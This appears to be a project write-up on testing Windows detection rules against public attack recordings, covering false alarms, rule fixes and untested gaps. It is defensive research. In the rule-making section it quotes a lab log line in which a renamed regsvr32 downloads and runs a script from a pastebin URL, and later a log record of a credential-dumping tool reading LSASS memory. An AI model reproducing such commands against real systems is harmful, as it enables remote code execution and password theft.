# How I tested 12 detection rules, and what broke

A detection rule watches computer logs and raises an alert when it sees signs of an attack. Writing one is easy. Knowing whether it works is hard, so I built a project that measures it.

## The short version

| Question | Answer |
|---|---|
| Do the rules find attacks? | Yes, in the recordings I wrote them for. On attacks they had never seen, they caught 17 of 29. |
| Do they raise false alarms? | Tuning cut them from 1,802 to 5 on three normal machines. On four new machines, one rule raised 6,246. |
| Did I fix that rule? | Mostly. Version 2 raised 2 false alarms on all seven machines. It also misses four recordings that version 1 caught. |
| Do they work in a real SIEM? | Yes. Elasticsearch returned the same events as my test engine for all 16 rules. |

## The problem

A rule can fail in two ways. It can miss the attack, or it can raise so many false alarms that people stop reading them. Both are easy to overlook, because a rule that does not work looks the same as a quiet day.

So I set one condition for this project: no rule counts as finished until there is evidence for what it catches, what it misses and how noisy it is.

## The data

I did not carry out any attacks. I used public recordings made by other people in test labs, and logs from computers where nothing bad happened.

| Data | Size | Used for |
|---|---:|---|
| First attack lab, [EVTX-ATTACK-SAMPLES](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES) | 278 recordings | Writing the rules |
| Three normal machines, [evtx-baseline](https://github.com/NextronSystems/evtx-baseline) | 1,478,223 events | Tuning |
| Four other normal machines, same source | 5,133,016 events | Testing after the rules were locked |
| Second attack lab, [Security-Datasets](https://github.com/OTRF/Security-Datasets) | 117 recordings | Testing after the rules were locked |

The split matters most. If I test a rule on the logs I tuned it with, I only learn that I can tune.

## How one rule was made

Attackers like to use programs that Windows already trusts. One of them is `regsvr32`, which can download a script and run it. My first draft looked for that name, and for two others like it:

```yaml
Image|endswith: '\regsvr32.exe'
```

Then I read a recording where the attacker had copied the program and called it `jabber.exe`, like the chat app:

```
Image         C:\ProgramData\jabber.exe
CommandLine   jabber.exe  /u /s /i:http://pastebin.com/raw/H4A4iDTA .\jabber.dll
```

The draft saw nothing. The name had changed, but the options had not, because the program needs them. So [the final rule](../rules/script-proxy-execution.yml) looks at the options.

I worked this way for every rule. I read the events, wrote down the exact record numbers the rule must find, and let a test check them. If a later change loses one of those records, the build fails.

## The rule that broke

Windows keeps the passwords of logged-in users in the memory of a process called LSASS, so attackers try to read it. My rule for this raised 4 alerts on the machines I tuned on. If I had stopped there, I would have called it finished.

Then I locked all 12 rules and ran them on four new machines. This one rule raised 6,246 alerts.

<picture>
  <source media="(max-width: 600px) and (prefers-color-scheme: dark)" srcset="images/finding-lsass-phone-dark.png">
  <source media="(max-width: 600px)" srcset="images/finding-lsass-phone-light.png">
  <source media="(prefers-color-scheme: dark)" srcset="images/finding-lsass-dark.png">
  <img src="images/finding-lsass-light.png" alt="Bar chart. Process Explorer caused 3,750 LSASS alerts, an Avast installer 2,379, and 16 other programs 121 together.">
</picture>

*Two harmless programs caused 98% of the alerts, and neither had raised one on my tuning machines.*

Process Explorer is a tool that administrators use every day. The other program was an Avast installer. My rule trusted a few Windows programs and the Program Files folders. These two ran from a user's Downloads and Temp folders.

I could have added two more exceptions and reported a clean result. But then the test would mean nothing, so the locked result stays in the project.

## Fixing the rule that broke

Version 1 trusted programs by their location. Version 2 trusts nobody by name or folder, because an attacker can copy a name. It looks at how the program asked for the memory. Normal software goes in through a Windows file called `ntdll.dll`, and password stealers often do not:

```
SourceImage   C:\Users\administrator\Desktop\x64\Outflank-Dumpert.exe
TargetImage   C:\Windows\system32\lsass.exe
CallTrace     C:\Users\administrator\Desktop\x64\Outflank-Dumpert.exe+134da|...
```

The call trace starts inside the tool itself, so it skipped Windows on the way in.

<picture>
  <source media="(max-width: 600px) and (prefers-color-scheme: dark)" srcset="images/two-versions-phone-dark.png">
  <source media="(max-width: 600px)" srcset="images/two-versions-phone-light.png">
  <source media="(prefers-color-scheme: dark)" srcset="images/two-versions-dark.png">
  <img src="images/two-versions-light.png" alt="Bar chart of LSASS false alarms. Version 1 raised 4 on three tuning machines and 6,246 on four new machines. Version 2 raised 2 on all seven.">
</picture>

*Version 2 was tuned with all seven machines in view, so its 2 is a weaker result than it looks.*

The fix has a price:

- It misses four recordings in the first lab that version 1 caught. [Example 4](examples.md#4-a-password-theft-that-looks-normal) shows one.
- In the second lab it caught all six password theft attacks, but it also raised 16 alerts outside them. Nine came from PowerShell remoting ([example 3](examples.md#3-someone-lists-the-running-programs)) and six from an Azure log collector.

I think it is a good trade. Nobody keeps a rule switched on that raises 6,246 false alarms.

Three new rules came with this round. The table also shows version 2:

<!-- next -->
| Rule | ATT&CK | First lab | Second lab | Alerts before | Alerts after |
|---|---|---:|---:|---:|---:|
| [LSASS memory access, version 2](rules/lsass-memory-access-v2.md) | [T1003.001](https://attack.mitre.org/techniques/T1003/001/) | 9 | 6 of 6 | 6,250 | 2 |
| [Suspicious scheduled task](rules/scheduled-task-creation.md) | [T1053.005](https://attack.mitre.org/techniques/T1053/005/) | 5 | 3 of 4 | 32 | 6 |
| [PsExec, even when renamed](rules/psexec-named-pipe.md) | [T1021.002](https://attack.mitre.org/techniques/T1021/002/)<br>[T1569.002](https://attack.mitre.org/techniques/T1569/002/) | 2 | 1 of 1 | 0 | 0 |
| [BITS job starts a program](rules/bits-job-persistence.md) | [T1197](https://attack.mitre.org/techniques/T1197/) | 3 | no attack to test | 547 | 0 |
<!-- /next -->

## Three more lessons

### Zero alerts can mean zero logs

The DCSync rule has never raised a false alarm. It sounds perfect, but the seven normal machines contain **0** events of the type it reads. That is not a good result, it is no result. RuleProof counts how many events each rule could check, and marks these cells as untested.

### A noisy rule can also miss more

Some attacks change which program Windows opens for a link type, so that it starts as administrator. The first draft watched for any change like that:

```yaml
TargetObject|contains: '\shell\open\command'
```

Normal installers do the same thing, so it raised 4,970 false alarms on seven machines. It also missed two attacks. The final rule looks only in the user's own settings, at a short list of keys known to be abused. On the same machines it raised no false alarms, and it finds both attacks. Compare the [draft](../rules/drafts/uac-bypass-registry-hijack.yml) with the [final rule](../rules/uac-bypass-registry-hijack.yml).

### A query can look right and never work

I converted the rules for Microsoft Defender. For the UAC rule, the converter gave me this with no error:

```kusto
RegistryKey =~ "HKEY_USERS*"
```

In that language `=~` means "equals", so the `*` is just a star, and no registry key contains one. The query would run every day and never find anything. [The converter script](../tools/convert_kql.py) now rejects queries like this and builds a different one for Sentinel. Ten of the 12 rules have a usable Microsoft version, and [the reasons for the rest](../results/kql.json) are saved.

## What still gets past

<picture>
  <source media="(max-width: 600px) and (prefers-color-scheme: dark)" srcset="images/finding-missed-phone-dark.png">
  <source media="(max-width: 600px)" srcset="images/finding-missed-phone-light.png">
  <source media="(prefers-color-scheme: dark)" srcset="images/finding-missed-dark.png">
  <img src="images/finding-missed-light.png" alt="One dot for each recording from the second lab. 17 are filled and 12 are empty. Most empty dots are remote execution.">
</picture>

*Eleven of the 12 misses are remote execution. My rule finds one toolkit, and this lab used two others.*

This is the biggest gap. My rule knows how Impacket writes its commands. The second lab used Empire and Covenant, which do the same job in a different way.

A coverage chart usually hides this, because it only shows that a rule exists. This one shows how many attacks were caught in the second lab:

<picture>
  <source media="(max-width: 600px) and (prefers-color-scheme: dark)" srcset="images/coverage-phone-dark.png">
  <source media="(max-width: 600px)" srcset="images/coverage-phone-light.png">
  <source media="(prefers-color-scheme: dark)" srcset="images/coverage-dark.png">
  <img src="images/coverage-light.png" alt="ATT&CK coverage by tactic. 20 techniques. Filled boxes caught every recording in the second lab. Windows admin shares caught 1 of 7 and WMI 1 of 6. Seven techniques were only tested in the first lab.">
</picture>

*Even a filled box often means one recording. There are no rules for discovery, collection, command and control, exfiltration or impact.*

You can open the same coverage in [ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/) with [this layer file](rules/attack-navigator-layer.json).

## Compared with my earlier tool

[WinTrace](https://github.com/vicuvi1/wintrace) is a Windows log tool I built before this. I ran it on the same 278 recordings with `ruleproof wintrace`:

| | Recordings |
|---|---:|
| Both raised an alert | 22 |
| Only RuleProof | 38 |
| Only WinTrace | 28 |
| Neither | 190 |

- **RuleProof finds more of what it was built for.** WinTrace raised no alert in any of the recordings for the UAC, Impacket and PsExec rules.
- **WinTrace notices other things,** such as programs added to startup and logons with a stolen password hash.
- **WinTrace alerts on more LSASS recordings:** 12 of 14, against 9 for version 2 of my rule.

The comparison is not neutral. I wrote these rules while looking at these recordings, which helps RuleProof. Any WinTrace alert counts as a hit, whatever it is about, which helps WinTrace. A cleared log is left out of the counts above, because the people who made the recordings often cleared the log themselves. I did not measure WinTrace's false alarms.

## What I would do next

1. Write rules for remote execution that do not depend on one toolkit, since that is where 11 of the 12 misses are.
2. Test version 2 of the LSASS rule on new machines, because it has not had a fair test for false alarms yet.
3. Record attacks in my own Windows VM. [The scripts are ready](../lab/README.md), but I have not run them on Windows yet.

## What this does not prove

The attacks are lab recordings, not break-ins at real companies. The normal machines are lab computers, and an office would give a different number of false alarms. The Splunk and Microsoft queries were converted but never run. The [README](../README.md#what-this-does-not-prove) has the full list, and every number here comes from the files in [`results/`](../results).

I built this project with AI assistance.
